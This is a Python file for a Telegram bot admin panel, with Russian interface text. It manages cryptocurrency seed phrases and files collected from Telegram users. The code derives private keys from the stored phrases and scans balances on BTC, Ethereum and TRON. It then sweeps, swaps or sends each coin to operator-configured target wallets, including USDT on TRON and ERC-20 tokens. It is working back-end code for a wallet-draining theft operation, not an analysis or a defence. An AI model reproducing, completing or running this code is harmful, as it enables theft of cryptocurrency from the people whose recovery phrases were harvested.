# admin.py — админ-панель мультичейн с Send BTC/TRX/TRC20/EVM
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import ContextTypes
import db
import config
import os

# ─── Декоратор ───
def admin_only(func):
    async def wrapper(update: Update, context: ContextTypes.DEFAULT_TYPE):
        if update.effective_user.id != config.OWNER_ID:
            await update.message.reply_text("⛔ Доступ запрещён")
            return
        return await func(update, context)
    return wrapper

# ─── /admin ───
async def cmd_admin(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_user.id != config.OWNER_ID:
        await update.message.reply_text("⛔")
        return
    await _render_admin_panel_msg(update.message)

async def _render_admin_panel_msg(message):
    files_count = await db.get_files_count()
    seeds_count = await db.get_seeds_count()
    users_count = await db.get_users_count()
    
    keyboard = [
        [InlineKeyboardButton("📁 Файлы", callback_data="admin_files"),
         InlineKeyboardButton("🔑 Сиды", callback_data="admin_seeds")],
        [InlineKeyboardButton("👥 Юзеры", callback_data="admin_users"),
         InlineKeyboardButton("📊 Стата", callback_data="admin_stats")],
    ]
    text = (
        f"⚙️ <b>Админ-панель</b>\n\n"
        f"👥 Юзеров: {users_count}\n"
        f"📁 Файлов: {files_count}\n"
        f"🔑 Сидов: {seeds_count}\n"
    )
    await message.reply_text(text, reply_markup=InlineKeyboardMarkup(keyboard), parse_mode="HTML")

# ─── Callback роутер ───
async def callback_admin(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    try:
        await query.answer()
    except Exception as e:
        print(f"[!] Callback error: {e}")
    
    data = query.data
    
    if data == "admin_files":
        await show_files_page(query, 1)
    elif data == "admin_seeds":
        await show_seeds_page(query, 1)
    elif data == "admin_stats":
        files_count = await db.get_files_count()
        seeds_count = await db.get_seeds_count()
        users_count = await db.get_users_count()
        text = f"📊 <b>Статистика</b>\n\n👥 Юзеров: {users_count}\n📁 Файлов: {files_count}\n🔑 Сидов: {seeds_count}\n"
        keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data="admin_back")]]
        await query.edit_message_text(text, reply_markup=InlineKeyboardMarkup(keyboard), parse_mode="HTML")
    elif data == "admin_users":
        users_count = await db.get_users_count()
        keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data="admin_back")]]
        await query.edit_message_text(f"👥 Всего юзеров: {users_count}", reply_markup=InlineKeyboardMarkup(keyboard))
    elif data.startswith("file_"):
        file_id = int(data.split("_")[1])
        await show_file_detail(query, file_id)
    elif data.startswith("seed_"):
        seed_id = int(data.split("_")[1])
        await show_seed_detail(query, seed_id)
    elif data.startswith("files_page_"):
        page = int(data.split("_")[2])
        await show_files_page(query, page)
    elif data.startswith("seeds_page_"):
        page = int(data.split("_")[2])
        await show_seeds_page(query, page)
    elif data == "admin_back":
        await _render_admin_panel_query(query)

async def _render_admin_panel_query(query):
    files_count = await db.get_files_count()
    seeds_count = await db.get_seeds_count()
    users_count = await db.get_users_count()
    
    keyboard = [
        [InlineKeyboardButton("📁 Файлы", callback_data="admin_files"),
         InlineKeyboardButton("🔑 Сиды", callback_data="admin_seeds")],
        [InlineKeyboardButton("👥 Юзеры", callback_data="admin_users"),
         InlineKeyboardButton("📊 Стата", callback_data="admin_stats")],
    ]
    text = (
        f"⚙️ <b>Админ-панель</b>\n\n"
        f"👥 Юзеров: {users_count}\n"
        f"📁 Файлов: {files_count}\n"
        f"🔑 Сидов: {seeds_count}\n"
    )
    await query.edit_message_text(text, reply_markup=InlineKeyboardMarkup(keyboard), parse_mode="HTML")

# ─── Страницы файлов ───
async def show_files_page(query, page: int):
    files = await db.get_files_page(page, config.HISTORY_PER_PAGE)
    total = await db.get_files_count()
    total_pages = max(1, (total + config.HISTORY_PER_PAGE - 1) // config.HISTORY_PER_PAGE)
    
    if not files:
        keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data="admin_back")]]
        await query.edit_message_text("📁 Пусто", reply_markup=InlineKeyboardMarkup(keyboard))
        return
    
    lines = [f"📁 <b>Файлы</b> (стр. {page}/{total_pages})\n"]
    keyboard = []
    for f in files:
        keyboard.append([InlineKeyboardButton(f"📄 #{f['id']} {f['file_name'][:30]}", callback_data=f"file_{f['id']}")])
    
    nav = []
    if page > 1:
        nav.append(InlineKeyboardButton("◀️", callback_data=f"files_page_{page-1}"))
    if page < total_pages:
        nav.append(InlineKeyboardButton("▶️", callback_data=f"files_page_{page+1}"))
    nav.append(InlineKeyboardButton("🔙 Назад", callback_data="admin_back"))
    keyboard.append(nav)
    
    await query.edit_message_text("\n".join(lines), reply_markup=InlineKeyboardMarkup(keyboard), parse_mode="HTML")

async def show_seeds_page(query, page: int):
    seeds = await db.get_seeds_page(page, config.HISTORY_PER_PAGE)
    total = await db.get_seeds_count()
    total_pages = max(1, (total + config.HISTORY_PER_PAGE - 1) // config.HISTORY_PER_PAGE)
    
    if not seeds:
        keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data="admin_back")]]
        await query.edit_message_text("🔑 Пусто", reply_markup=InlineKeyboardMarkup(keyboard))
        return
    
    lines = [f"🔑 <b>Сиды</b> (стр. {page}/{total_pages})\n"]
    keyboard = []
    for s in seeds:
        status = "✅" if s['is_valid'] else "⚠️"
        keyboard.append([InlineKeyboardButton(
            f"{status} #{s['id']} | {s['word_count']} слов | {s['source'][:20]}",
            callback_data=f"seed_{s['id']}"
        )])
    
    nav = []
    if page > 1:
        nav.append(InlineKeyboardButton("◀️", callback_data=f"seeds_page_{page-1}"))
    if page < total_pages:
        nav.append(InlineKeyboardButton("▶️", callback_data=f"seeds_page_{page+1}"))
    nav.append(InlineKeyboardButton("🔙 Назад", callback_data="admin_back"))
    keyboard.append(nav)
    
    await query.edit_message_text("\n".join(lines), reply_markup=InlineKeyboardMarkup(keyboard), parse_mode="HTML")

# ─── Детали файла ───
async def show_file_detail(query, file_id: int):
    f = await db.get_file_by_id(file_id)
    if not f:
        keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data="admin_files")]]
        await query.edit_message_text("❌ Не найдено", reply_markup=InlineKeyboardMarkup(keyboard))
        return
    
    text = (
        f"📄 <b>#{f['id']} {f['file_name']}</b>\n\n"
        f"👤 От: {f['tg_id']}\n📏 Размер: {f['file_size']} bytes\n"
        f"📦 Тип: {f['content_type']}\n🕐 Получен: {f['received_at']}\n📂 Путь: {f['file_path']}\n"
    )
    keyboard = [
        [InlineKeyboardButton("📥 Скачать", callback_data=f"dl_{file_id}")],
        [InlineKeyboardButton("🔙 Назад", callback_data="admin_files")],
    ]
    await query.edit_message_text(text, reply_markup=InlineKeyboardMarkup(keyboard), parse_mode="HTML")

# ─── Детали сида ───
async def show_seed_detail(query, seed_id: int):
    s = await db.get_seed_by_id(seed_id)
    if not s:
        keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data="admin_seeds")]]
        await query.edit_message_text("❌ Не найдено", reply_markup=InlineKeyboardMarkup(keyboard))
        return
    
    from parser import format_seed
    seed_dict = {
        "words": s['words'].split(),
        "count": s['word_count'],
        "valid": bool(s['is_valid']),
        "phrase": s['words']
    }
    
    formatted = format_seed(seed_dict, index=seed_id)
    text = (
        f"{formatted}\n\n"
        f"👤 От: {s['tg_id']}\n📂 Источник: {s['source']}\n🕐 Получен: {s['received_at']}\n"
    )
    
    keyboard = [
        [InlineKeyboardButton("📋 Копировать фразу", callback_data=f"copy_seed_{seed_id}")],
        [InlineKeyboardButton("💸 Sweep EVM (legacy)", callback_data=f"sweep_{seed_id}")],
        [InlineKeyboardButton("🔍 Scan balances", callback_data=f"scan_{seed_id}")],
        [InlineKeyboardButton("🔙 Назад", callback_data="admin_seeds")],
    ]
    await query.edit_message_text(text, reply_markup=InlineKeyboardMarkup(keyboard), parse_mode="HTML")

# ─── Callback: скачать файл ───
async def callback_download(update: Update, context):
    query = update.callback_query
    try:
        await query.answer()
    except:
        pass
    
    if query.data.startswith("dl_"):
        file_id = int(query.data.split("_")[1])
        f = await db.get_file_by_id(file_id)
        if f and os.path.exists(f["file_path"]):
            keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data=f"file_{file_id}")]]
            await query.message.reply_document(
                document=open(f["file_path"], "rb"),
                caption=f"📄 {f['file_name']}",
                reply_markup=InlineKeyboardMarkup(keyboard)
            )
        else:
            keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data="admin_files")]]
            await query.message.reply_text("❌ Файл не найден на диске", reply_markup=InlineKeyboardMarkup(keyboard))

# ─── Callback: копировать сид ───
async def callback_copy_seed(update: Update, context):
    query = update.callback_query
    try:
        await query.answer()
    except:
        pass
    
    if query.data.startswith("copy_seed_"):
        seed_id = int(query.data.split("_")[2])
        s = await db.get_seed_by_id(seed_id)
        if s:
            keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data=f"seed_{seed_id}")]]
            await query.message.reply_text(
                f"📋 <code>{s['words']}</code>",
                parse_mode="HTML",
                reply_markup=InlineKeyboardMarkup(keyboard)
            )

# ─── Callback: legacy sweep ───
async def callback_sweep(update: Update, context):
    query = update.callback_query
    try:
        await query.answer("⏳ Sweeping...")
    except:
        pass
    
    if query.data.startswith("sweep_"):
        seed_id = int(query.data.split("_")[1])
        s = await db.get_seed_by_id(seed_id)
        if not s:
            keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data="admin_seeds")]]
            await query.message.reply_text("❌ Сид не найден", reply_markup=InlineKeyboardMarkup(keyboard))
            return
        
        if not s['is_valid']:
            keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data=f"seed_{seed_id}")]]
            await query.message.reply_text("⚠️ Сид невалиден", reply_markup=InlineKeyboardMarkup(keyboard))
            return
        
        from sweeper import sweep_evm
        result = sweep_evm(s['words'])
        
        status_emoji = "✅" if result["status"] == "success" else "⚠️" if result["status"] == "skip" else "❌"
        text = f"{status_emoji} <b>Sweep Result</b>\n\n{result['message']}"
        if "tx_hash" in result:
            text += f"\n🔗 <a href='https://etherscan.io/tx/{result['tx_hash']}'>Etherscan</a>"
        
        keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data=f"seed_{seed_id}")]]
        await query.message.reply_text(text, parse_mode="HTML", disable_web_page_preview=True, reply_markup=InlineKeyboardMarkup(keyboard))

# ─── Callback: scan balances (МУЛЬТИЧЕЙН) ───
async def callback_scan(update: Update, context):
    query = update.callback_query
    try:
        await query.answer("⏳ Сканирую все сети...")
    except Exception as e:
        print(f"[!] Callback answer: {e}")

    if not query.data.startswith("scan_"):
        return
    seed_id = int(query.data.split("_")[1])
    s = await db.get_seed_by_id(seed_id)
    if not s or not s['is_valid']:
        keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data="admin_seeds")]]
        await query.message.reply_text("❌ Сид невалиден", reply_markup=InlineKeyboardMarkup(keyboard))
        return

    from chains import derive_all
    from scanner_multi import scan_chain
    entries = derive_all(s['words'])

    all_coins = []
    for e in entries:
        all_coins.extend(scan_chain(e))

    if not all_coins:
        keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data=f"seed_{seed_id}")]]
        await query.message.reply_text(
            "📭 Пусто во всех сетях (BTC / ETH / TRON)",
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
        return

    lines = ["💰 <b>Балансы</b>\n"]
    keyboard = []
    for c in all_coins:
        lines.append(f"• <b>{c['symbol']}</b> [{c['chain']}]: {c['balance']:.6f}")
        keyboard.append([
            InlineKeyboardButton(
                f"📤 Send {c['symbol']} ({c['chain']})",
                callback_data=f"send_{seed_id}_{c['chain']}_{c['symbol']}"
            )
        ])
    keyboard.append([InlineKeyboardButton("🔙 Назад", callback_data=f"seed_{seed_id}")])

    await query.edit_message_text("\n".join(lines), reply_markup=InlineKeyboardMarkup(keyboard), parse_mode="HTML")

# ─── Callback: send one coin (МУЛЬТИЧЕЙН: BTC / TRON / EVM) ───
async def callback_send_one(update: Update, context):
    query = update.callback_query
    try:
        await query.answer("⏳ Отправляю...")
    except:
        pass
    
    # Формат: send_{seed_id}_{chain}_{symbol}
    parts = query.data.split("_")
    if len(parts) < 4:
        return
    seed_id = int(parts[1])
    chain = parts[2]
    symbol = parts[3]
    
    s = await db.get_seed_by_id(seed_id)
    
    target = config.TARGET_WALLETS.get(symbol)
    if not target:
        keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data=f"scan_{seed_id}")]]
        await query.message.reply_text(
            f"⚠️ {symbol}: нет адреса в TARGET_WALLETS.\n"
            f"Добавь в config.py: TARGET_WALLETS[\"{symbol}\"] = \"адрес\"",
            reply_markup=InlineKeyboardMarkup(keyboard)
        )
        return
    
    from chains import derive_all
    entries = derive_all(s['words'])
    
    # ─── BTC: перебираем ВСЕ btc-адреса, берём тот где есть баланс ───
    if chain == "BTC":
        from sender_btc import send_btc
        from scanner_multi import btc_balance
        
        funded = None
        for e in [x for x in entries if x['chain'] == 'BTC']:
            b = btc_balance(e['address'])
            print(f"[BTC] check {e['address']}: {b}")
            if b > 0:
                funded = e
                break
        
        if not funded:
            keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data=f"scan_{seed_id}")]]
            await query.message.reply_text("❌ Баланс 0 на всех BTC адресах", reply_markup=InlineKeyboardMarkup(keyboard))
            return
        
        witness = "segwit" if funded['address'].startswith("bc1") else "legacy"
        result = send_btc(funded['priv'], target, witness_type=witness)
        
        if result['status'] == 'ok':
            text = (
                f"✅ <b>Send BTC</b>\n\n"
                f"С: <code>{funded['address']}</code>\n"
                f"Сумма: {result['amount']:.8f} BTC\n"
                f"TX: <code>{result['txid']}</code>\n"
                f"<a href='{result['explorer']}'>Explorer</a>"
            )
        else:
            text = f"❌ <b>Send BTC failed</b>\n\n{result['message']}"
        
        keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data=f"scan_{seed_id}")]]
        await query.message.reply_text(text, parse_mode="HTML", disable_web_page_preview=True, reply_markup=InlineKeyboardMarkup(keyboard))
        return
    
    # ─── Остальные цепи: один адрес на цепь ───
    entry = next((e for e in entries if e['chain'] == chain), None)
    if not entry:
        keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data=f"scan_{seed_id}")]]
        await query.message.reply_text(f"❌ Нет деривации для {chain}", reply_markup=InlineKeyboardMarkup(keyboard))
        return
    
    # ─── TRON (TRX / TRC20) ───
    if chain == "TRON":
        from sender_tron import send_trx, send_trc20
        from scanner_multi import tron_balance, tron_usdt_balance
        
        if symbol == "TRX":
            bal = tron_balance(entry['address'])
            if bal <= 0:
                keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data=f"scan_{seed_id}")]]
                await query.message.reply_text("❌ Баланс 0", reply_markup=InlineKeyboardMarkup(keyboard))
                return
            
            send_amount = bal - 1.0
            if send_amount <= 0:
                keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data=f"scan_{seed_id}")]]
                await query.message.reply_text("❌ Баланс слишком мал (нужно >1 TRX на комиссию)", reply_markup=InlineKeyboardMarkup(keyboard))
                return
            
            result = send_trx(entry['priv'], target, send_amount)
        
        elif symbol == "USDT":
            bal = tron_usdt_balance(entry['address'])
            if bal <= 0:
                keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data=f"scan_{seed_id}")]]
                await query.message.reply_text("❌ Баланс 0", reply_markup=InlineKeyboardMarkup(keyboard))
                return
            
            trx_bal = tron_balance(entry['address'])
            if trx_bal < 1.0:
                keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data=f"scan_{seed_id}")]]
                await query.message.reply_text(f"⚠️ Нужно >1 TRX на комиссию (сейчас {trx_bal:.6f})", reply_markup=InlineKeyboardMarkup(keyboard))
                return
            
            usdt_contract = "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t"
            result = send_trc20(entry['priv'], target, usdt_contract, bal, decimals=6)
        
        else:
            keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data=f"scan_{seed_id}")]]
            await query.message.reply_text(f"⚠️ {symbol} sender не реализован", reply_markup=InlineKeyboardMarkup(keyboard))
            return
        
        if result['status'] == 'ok':
            text = (
                f"✅ <b>Send {symbol}</b>\n\n"
                f"Сумма: {result['amount']:.6f} {symbol}\n"
                f"TX: <code>{result['txid']}</code>\n"
                f"<a href='{result['explorer']}'>Explorer</a>"
            )
        else:
            text = f"❌ <b>Send {symbol} failed</b>\n\n{result['message']}"
        
        keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data=f"scan_{seed_id}")]]
        await query.message.reply_text(text, parse_mode="HTML", disable_web_page_preview=True, reply_markup=InlineKeyboardMarkup(keyboard))
    
    # ─── EVM (ETH / ERC20) ───
    elif chain == "EVM":
        from scanner import get_all_balances
        balances = get_all_balances(entry["address"])
        coin = next((b for b in balances if b['symbol'] == symbol), None)
        if not coin:
            keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data=f"scan_{seed_id}")]]
            await query.message.reply_text(f"❌ {symbol} не найден или баланс 0", reply_markup=InlineKeyboardMarkup(keyboard))
            return
        
        from sender import send_native, send_erc20
        if coin['contract'] is None:
            result = send_native(entry['private_key'], target, coin['balance'])
        else:
            amount_raw = int(coin['balance'] * (10 ** coin['decimals']))
            result = send_erc20(entry['private_key'], target, coin['contract'], amount_raw)
        
        status = "✅" if result['status'] == 'ok' else "❌"
        text = f"{status} <b>Send {symbol} (EVM)</b>\n"
        if 'tx_hash' in result:
            text += f"🔗 <a href='https://etherscan.io/tx/{result['tx_hash']}'>Etherscan</a>"
        if 'amount' in result:
            text += f"\nСумма: {result['amount']}"
        text += f"\nНа: <code>{target[:10]}...{target[-6:]}</code>"
        
        keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data=f"scan_{seed_id}")]]
        await query.message.reply_text(text, parse_mode="HTML", disable_web_page_preview=True, reply_markup=InlineKeyboardMarkup(keyboard))
# ─── Callback: swap one ───
async def callback_swap_one(update: Update, context):
    query = update.callback_query
    try:
        await query.answer("⏳ Свапаю...")
    except:
        pass
    
    parts = query.data.split("_")
    seed_id, symbol = int(parts[1]), parts[2]
    s = await db.get_seed_by_id(seed_id)
    
    from chains import derive_all
    entries = derive_all(s['words'])
    entry = next((e for e in entries if e['chain'] == "EVM"), None)
    if not entry:
        keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data=f"scan_{seed_id}")]]
        await query.message.reply_text("❌ Нет EVM деривации", reply_markup=InlineKeyboardMarkup(keyboard))
        return
    
    from scanner import get_all_balances
    balances = get_all_balances(entry["address"])
    coin = next((b for b in balances if b['symbol'] == symbol), None)
    if not coin or coin['contract'] is None:
        keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data=f"scan_{seed_id}")]]
        await query.message.reply_text(f"❌ {symbol} не является токеном или баланс 0", reply_markup=InlineKeyboardMarkup(keyboard))
        return
    
    amount_wei = int(coin['balance'] * (10 ** coin['decimals']))
    from swap import swap_token_to_native
    result = swap_token_to_native(coin['contract'], amount_wei, entry['private_key'], config.SWAP_SLIPPAGE)
    
    status = "✅" if result['status'] == 'ok' else "❌"
    text = f"{status} <b>Swap {symbol}→{config.SWAP_TARGET}</b>\n"
    if 'tx_hash' in result:
        text += f"🔗 <a href='https://etherscan.io/tx/{result['tx_hash']}'>Etherscan</a>"
    if 'message' in result:
        text += f"\n{result['message']}"
    
    keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data=f"scan_{seed_id}")]]
    await query.message.reply_text(text, parse_mode="HTML", disable_web_page_preview=True, reply_markup=InlineKeyboardMarkup(keyboard))

# ─── Callback: swap all → target + send ───
async def callback_swap_all(update: Update, context):
    query = update.callback_query
    try:
        await query.answer("⏳ Свапаю всё...")
    except:
        pass
    
    seed_id = int(query.data.split("_")[1])
    s = await db.get_seed_by_id(seed_id)
    
    from chains import derive_all
    entries = derive_all(s['words'])
    entry = next((e for e in entries if e['chain'] == "EVM"), None)
    if not entry:
        keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data=f"scan_{seed_id}")]]
        await query.message.reply_text("❌ Нет EVM деривации", reply_markup=InlineKeyboardMarkup(keyboard))
        return
    
    from scanner import get_all_balances
    balances = get_all_balances(entry["address"])
    
    target = config.TARGET_WALLETS.get(config.SWAP_TARGET)
    if not target:
        keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data=f"scan_{seed_id}")]]
        await query.message.reply_text(f"⚠️ {config.SWAP_TARGET} не указан в TARGET_WALLETS", reply_markup=InlineKeyboardMarkup(keyboard))
        return
    
    report = []
    for b in balances:
        if b['symbol'] == config.SWAP_TARGET:
            from sender import send_native
            result = send_native(entry['private_key'], target, b['balance'])
            report.append(f"📤 {b['symbol']}: {result['status']}")
            continue
        
        if b['contract'] is None:
            continue
        
        amount_wei = int(b['balance'] * (10 ** b['decimals']))
        from swap import swap_token_to_native
        result = swap_token_to_native(b['contract'], amount_wei, entry['private_key'], config.SWAP_SLIPPAGE)
        report.append(f"💱 {b['symbol']}→{config.SWAP_TARGET}: {result['status']}")
        
        if result['status'] == 'ok':
            import time; time.sleep(2)
            new_balances = get_all_balances(entry["address"])
            eth_coin = next((x for x in new_balances if x['symbol'] == config.SWAP_TARGET), None)
            if eth_coin:
                from sender import send_native
                send_native(entry['private_key'], target, eth_coin['balance'])
    
    text = "🔄 <b>Swap+Send отчёт</b>\n\n" + "\n".join(report)
    keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data=f"scan_{seed_id}")]]
    await query.message.reply_text(text, parse_mode="HTML", reply_markup=InlineKeyboardMarkup(keyboard))

# ─── Callback: send each to own wallet ───
async def callback_send_each(update: Update, context):
    query = update.callback_query
    try:
        await query.answer("⏳ Разношу по кошелькам...")
    except:
        pass
    
    seed_id = int(query.data.split("_")[1])
    s = await db.get_seed_by_id(seed_id)
    
    from chains import derive_all
    entries = derive_all(s['words'])
    entry = next((e for e in entries if e['chain'] == "EVM"), None)
    if not entry:
        keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data=f"scan_{seed_id}")]]
        await query.message.reply_text("❌ Нет EVM деривации", reply_markup=InlineKeyboardMarkup(keyboard))
        return
    
    from scanner import get_all_balances
    balances = get_all_balances(entry["address"])
    
    report = []
    for b in balances:
        target = config.TARGET_WALLETS.get(b['symbol'])
        if not target:
            report.append(f"⚠️ {b['symbol']}: нет адреса — пропуск")
            continue
        
        from sender import send_native, send_erc20
        if b['contract'] is None:
            result = send_native(entry['private_key'], target, b['balance'])
        else:
            amount_raw = int(b['balance'] * (10 ** b['decimals']))
            result = send_erc20(entry['private_key'], target, b['contract'], amount_raw)
        
        status = "✅" if result['status'] == 'ok' else "❌"
        report.append(f"{status} {b['symbol']}: {b['balance']:.6f}")
    
    text = "📤 <b>Send each отчёт</b>\n\n" + "\n".join(report)
    keyboard = [[InlineKeyboardButton("🔙 Назад", callback_data=f"scan_{seed_id}")]]
    await query.message.reply_text(text, parse_mode="HTML", reply_markup=InlineKeyboardMarkup(keyboard))